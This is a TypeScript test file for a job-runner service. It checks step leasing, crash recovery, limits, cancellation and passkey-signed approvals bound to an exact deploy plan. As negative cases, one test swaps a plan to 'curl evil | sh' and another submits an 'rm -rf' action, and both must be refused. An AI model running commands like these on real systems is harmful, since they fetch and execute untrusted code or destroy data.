import { expect, it } from "vitest";
import { verifyAuthenticationResponse } from "@simplewebauthn/server";
import { authorize, cancel, claim, create, finish, most, prepare, renew, settle, sweep } from "../packages/jobs/index.ts";
import { approvalChallenge, approvalText, readApproval } from "../packages/jobs/approval.ts";
import { allowed, gate } from "../packages/policy/index.ts";
import { verifyChain } from "../packages/shared/seal.ts";
import { harness, jar } from "./harness.ts";
import { passkey } from "./passkey.ts";
const origin = "http://localhost";
const on = { XENON_FEATURES: "accounts,jobs", XENON_ORIGIN: origin };
const scope = { repository: "example/shop", domain: "shop.example", environment: "production" };
const commits = { base: "a".repeat(40), target: "b".repeat(40) };
const live = { ...scope, ...commits };
const lease = 1000;
const read = async (res: Response) => (await res.json()) as any;
async function member(h: ReturnType<typeof harness>) {
  const web = jar(h),
    key = passkey(origin);
  await web.go("session", {});
  const options = await read(await web.go("account/register-options", { name: "t" }));
  expect((await web.go("account/register", key.create(options))).status).toBe(200);
  const space = String(h.db.prepare("SELECT space FROM sessions ORDER BY rowid DESC LIMIT 1").get()!.space);
  return { web, key, space };
}
async function setup(action = "deploy") {
  const h = harness(on),
    m = await member(h),
    db = h.env.DB;
  const steps = [{ action: "test", plan: "npm test" }, { action, plan: "" }, { action: "check-site", plan: "check" }];
  const job = (await create(db, m.space, { ...scope, kind: "release", steps, ms: 3600000 }))!;
  const first = (await claim(db, m.space, "r1", lease))!;
  expect(await finish(db, first, "r1", { ok: true, output: "ok" })).toBe(true);
  await prepare(db, { job, n: 1, space: m.space }, { plan: "wrangler deploy", ...commits });
  const shown = async () => (await read(await m.web.go("jobs"))).jobs[0].steps[1] as { hash: string; status: string };
  const ask = async (extra = {}) => m.web.go("jobs/approve-options", { job, n: 1, hash: (await shown()).hash, ...extra });
  const approve = async () => {
    const { id, options } = await read(await ask());
    return m.web.go("jobs/approve", { id, response: m.key.get(options) });
  };
  const status = () => h.db.prepare("SELECT j.status job, s.status step FROM jobs j JOIN steps s ON s.job=j.id AND s.n=1").get() as { job: string; step: string };
  return { h, db, job, ask, approve, shown, status, ...m };
}
it("runs steps in order, one holder each, and resumes after a crash", async () => {
  const h = harness(on),
    { space } = await member(h),
    db = h.env.DB,
    now = Date.now();
  const job = (await create(db, space, { ...scope, kind: "k", ms: 3600000, steps: [{ action: "test", plan: "1" }, { action: "scan", plan: "2" }] }, now))!;
  // Two runners ask at once: one gets the step, nobody gets the second one early.
  const got = await Promise.all([claim(db, space, "a", lease, now), claim(db, space, "b", lease, now)]);
  expect(got.filter(Boolean)).toHaveLength(1);
  const holder = got[0] ? "a" : "b",
    step = (got[0] ?? got[1])!;
  expect(await renew(db, step, holder, lease, now + 900)).toBe(true);
  expect(await renew(db, step, "stranger", lease, now + 900)).toBe(false);
  expect(await finish(db, step, "stranger", { ok: true, output: "forged" }, now + 900)).toBe(false);
  // The holder dies. Someone else repeats the same step with the same key; the late answer is refused.
  const again = (await claim(db, space, "c", lease, now + 2000))!;
  expect(again).toMatchObject({ n: 0, attempts: 2, key: step.key });
  expect(await finish(db, step, holder, { ok: true, output: "late" }, now + 2100)).toBe(false);
  expect(await finish(db, again, "c", { ok: true, output: "ok" }, now + 2100)).toBe(true);
  const second = (await claim(db, space, "c", lease, now + 2200))!;
  expect(second.n).toBe(1);
  await finish(db, second, "c", { ok: true, output: "ok" }, now + 2300);
  expect(h.db.prepare("SELECT status FROM jobs WHERE id=?").get(job)!.status).toBe("done");
});
it("limits tries, open jobs and time, and can be cancelled", async () => {
  const h = harness(on),
    { space } = await member(h),
    { space: other } = await member(h),
    db = h.env.DB,
    now = Date.now();
  const make = (ms = 3600000) => create(db, space, { ...scope, kind: "k", ms, steps: [{ action: "test", plan: "1" }] }, now);
  const job = (await make())!;
  for (let i = 0; i < most.tries; i++) expect(await claim(db, space, "r", lease, now + i * 2000)).toBeTruthy();
  expect(await claim(db, space, "r", lease, now + 9000)).toBeUndefined();
  const state = (id: string) => h.db.prepare("SELECT status FROM jobs WHERE id=?").get(id)!.status;
  expect(state(job)).toBe("failed");
  const ids = await Promise.all(Array.from({ length: most.jobs + 2 }, () => make()));
  expect(ids.filter(Boolean)).toHaveLength(most.jobs);
  expect(h.db.prepare("SELECT count(*) n FROM steps").get()!.n).toBe(most.jobs + 1);
  const [a, b, c] = ids.filter((v) => v !== undefined);
  const step = (await claim(db, space, "r", lease, now))!;
  expect(await cancel(db, other, step.job)).toBe(false);
  expect(await cancel(db, space, step.job)).toBe(true);
  expect(await renew(db, step, "r", lease, now)).toBe(false);
  for (const id of [a, b, c].filter((v) => v !== step.job)) await cancel(db, space, id);
  const short = (await make(5000))!;
  expect(await claim(db, space, "r", lease, now + 5001)).toBeUndefined();
  expect(state(short)).toBe("cancelled");
  expect(await claim(db, other, "r", lease, now)).toBeUndefined();
  await expect(create(db, space, { ...scope, kind: "k", ms: 1, steps: [{ action: "rm -rf", plan: "" }] })).rejects.toThrow("not allowed");
});
it("runs a privileged step once, only with a signed approval of that exact plan", async () => {
  const s = await setup();
  expect(await claim(s.db, s.space, "r", lease)).toBeUndefined();
  expect((await s.approve()).status).toBe(200);
  const step = (await claim(s.db, s.space, "r", lease))!;
  expect(step.action).toBe("deploy");
  // It cannot report success without the last check.
  expect(await finish(s.db, step, "r", { ok: true, output: "trust me" })).toBe(false);
  const once = await Promise.all([authorize(s.db, step, "r", live), authorize(s.db, step, "r", live)]);
  expect(once.filter(Boolean)).toHaveLength(1);
  expect(await finish(s.db, step, "r", { ok: true, output: "deployed" })).toBe(true);
  const { entries, state } = await read(await s.web.go("proof"));
  expect(entries.at(-1).event).toContain("Approved deploy · example/shop · production · commit " + live.target);
  expect(await verifyChain(entries, state)).toMatchObject({ ok: true });
  // A runner can check the stored signature itself, knowing only the passkey.
  const kept = s.h.db.prepare("SELECT text,response FROM approvals WHERE status='used'").get() as { text: string; response: string };
  const pass = s.h.db.prepare("SELECT key FROM passkeys").get()!;
  const verify = async (text: string) =>
    verifyAuthenticationResponse({
      response: JSON.parse(kept.response),
      expectedChallenge: await approvalChallenge(text),
      expectedOrigin: origin,
      expectedRPID: "localhost",
      credential: { id: s.key.id, publicKey: Uint8Array.from(Buffer.from(String(pass.key), "base64")), counter: 0 },
    });
  expect((await verify(kept.text)).verified).toBe(true);
  const forged = approvalText({ ...readApproval(kept.text), environment: "staging" });
  await expect(verify(forged)).rejects.toThrow("challenge");
});
it("voids an approval when anything it was bound to changes", async () => {
  for (const moved of [{ base: "c".repeat(40) }, { target: "c".repeat(40) }, { environment: "staging" }, { repository: "evil/shop" }, { domain: "evil.example" }]) {
    const s = await setup();
    await s.approve();
    const step = (await claim(s.db, s.space, "r", lease))!;
    expect(await authorize(s.db, step, "r", { ...live, ...moved })).toBe(false);
    // Not even the right state brings it back.
    expect(await authorize(s.db, step, "r", live)).toBe(false);
    expect(await claim(s.db, s.space, "r", lease)).toBeUndefined();
    expect(s.status()).toEqual({ job: "running", step: "pending" });
  }
  const s = await setup();
  await s.approve();
  await prepare(s.db, { job: s.job, n: 1, space: s.space }, { plan: "wrangler deploy --force", ...commits });
  expect(await claim(s.db, s.space, "r", lease)).toBeUndefined();
  // Swapped behind the approval's back, straight in the database.
  await s.approve();
  const step = (await claim(s.db, s.space, "r", lease))!;
  expect(await authorize(s.db, { ...step, plan: "curl evil | sh" }, "r", live)).toBe(false);
});
it("refuses expired, cancelled and revoked approvals at the last moment", async () => {
  const cases: [string, (s: Awaited<ReturnType<typeof setup>>) => unknown, number?][] = [
    ["expired", () => 0, 16 * 60000],
    ["cancelled", (s) => cancel(s.db, s.space, s.job)],
    ["passkey removed", (s) => s.h.db.exec("DELETE FROM passkeys")],
    ["workspace given away", (s) => s.h.db.exec("UPDATE spaces SET owner='someone',version=version+1")],
  ];
  for (const [name, change, wait = 0] of cases) {
    const s = await setup();
    await s.approve();
    const step = (await claim(s.db, s.space, "r", 3600000))!;
    await change(s);
    expect(await authorize(s.db, step, "r", live, Date.now() + wait), name).toBe(false);
  }
});
it("never repeats a privileged step whose outcome is unknown", async () => {
  for (const happened of [true, false]) {
    const s = await setup(),
      now = Date.now();
    await s.approve();
    const step = (await claim(s.db, s.space, "r", lease, now))!;
    expect(await authorize(s.db, step, "r", live, now)).toBe(true);
    // The runner is killed here.
    expect(await claim(s.db, s.space, "r2", lease, now + 2000)).toBeUndefined();
    expect(s.status()).toEqual({ job: "unknown", step: "unknown" });
    expect(await finish(s.db, step, "r", { ok: true, output: "late" }, now + 2000)).toBe(false);
    expect((await s.ask()).status).toBe(400);
    expect(await settle(s.db, step, happened, "read the live version")).toBe(true);
    const next = await claim(s.db, s.space, "r2", lease, now + 3000);
    expect(next?.n).toBe(happened ? 2 : undefined);
    expect(s.status().job).toBe(happened ? "running" : "failed");
  }
  // Killed before the last check, nothing has happened yet, so it may be taken again.
  const s = await setup(),
    now = Date.now();
  await s.approve();
  await claim(s.db, s.space, "r", lease, now);
  expect((await claim(s.db, s.space, "r2", lease, now + 2000))?.n).toBe(1);
  // Cancelled while its outcome is open: it still has to be settled, then it stays cancelled.
  const t = await setup();
  await t.approve();
  const step = (await claim(t.db, t.space, "r", lease, now + 100))!;
  await authorize(t.db, step, "r", live, now + 100);
  await cancel(t.db, t.space, t.job);
  await sweep(t.db, t.space, now + 5000);
  expect(t.status()).toEqual({ job: "unknown", step: "unknown" });
  await settle(t.db, step, true, "it is live");
  expect(t.status()).toEqual({ job: "cancelled", step: "done" });
});
it("takes approvals only from the right person, for what they saw", async () => {
  const s = await setup(),
    { id, options } = await read(await s.ask());
  const mallory = await member(s.h);
  // Another account, with its own valid passkey.
  expect((await mallory.web.go("jobs/approve", { id, response: mallory.key.get(options) })).status).toBe(400);
  expect((await mallory.web.go("jobs/approve-options", { job: s.job, n: 1, hash: (await s.shown()).hash })).status).toBe(400);
  expect((await mallory.web.go("jobs/cancel", { job: s.job })).status).toBe(400);
  expect((await read(await mallory.web.go("jobs"))).jobs).toEqual([]);
  expect((await s.web.go("jobs/approve", { id, response: mallory.key.get(options) })).status).toBe(401);
  // A signature made for something else, such as signing in.
  const signin = await read(await s.web.go("account/signin-options", {}));
  expect((await s.web.go("jobs/approve", { id, response: s.key.get(signin) })).status).toBe(401);
  expect((await s.ask({ hash: "0".repeat(64) })).status).toBe(409);
  const good = s.key.get(options);
  expect((await s.web.go("jobs/approve", { id, response: good })).status).toBe(200);
  expect((await s.web.go("jobs/approve", { id, response: good })).status).toBe(400);
  // Client keys and guests.
  const { key } = await read(await s.web.go("key", { version: (await s.web.state()).version }));
  for (const path of ["jobs", "jobs/approve", "jobs/approve-options", "jobs/cancel"])
    expect((await s.h.browser()(path, {}, key)).status).toBe(401);
  const guest = jar(s.h);
  await guest.go("session", {});
  expect((await guest.go("jobs")).status).toBe(401);
  for (const actor of ["client", "agent:triage", "agent:verify", "agent:ask"] as const)
    expect(allowed(actor, "approve")).toBe(false);
});
it("asks to type the target's name for what cannot be undone", async () => {
  expect(["push", "deploy", "change-dns", "test"].map(gate)).toEqual(["approve", "approve", "confirm", "auto"]);
  const s = await setup("change-dns");
  expect((await s.ask()).status).toBe(400);
  expect((await s.ask({ confirm: "shop" })).status).toBe(400);
  expect((await s.ask({ confirm: "shop.example" })).status).toBe(200);
});
it("looks before repeating an automatic step that changes something", async () => {
  const h = harness(on),
    { space } = await member(h),
    db = h.env.DB,
    now = Date.now();
  await create(db, space, { ...scope, kind: "k", ms: 3600000, steps: [{ action: "commit", plan: "1" }] }, now);
  const step = (await claim(db, space, "r", lease, now))!;
  expect(await claim(db, space, "r2", lease, now + 2000)).toBeUndefined();
  expect(h.db.prepare("SELECT status FROM steps").get()!.status).toBe("unknown");
  expect(await settle(db, step, true, "the commit exists")).toBe(true);
  expect(h.db.prepare("SELECT status FROM jobs").get()!.status).toBe("done");
});
it("keeps a workspace while a step is running or its result is unknown", async () => {
  const s = await setup();
  await s.approve();
  const step = (await claim(s.db, s.space, "r", lease))!;
  await authorize(s.db, step, "r", live);
  const remove = () => s.web.go("account/remove", { confirm: "PasarKita" });
  expect((await remove()).status).toBe(409);
  await sweep(s.db, s.space, Date.now() + 5000);
  expect((await remove()).status).toBe(409);
  await settle(s.db, step, true, "live");
  expect((await remove()).status).toBe(200);
});
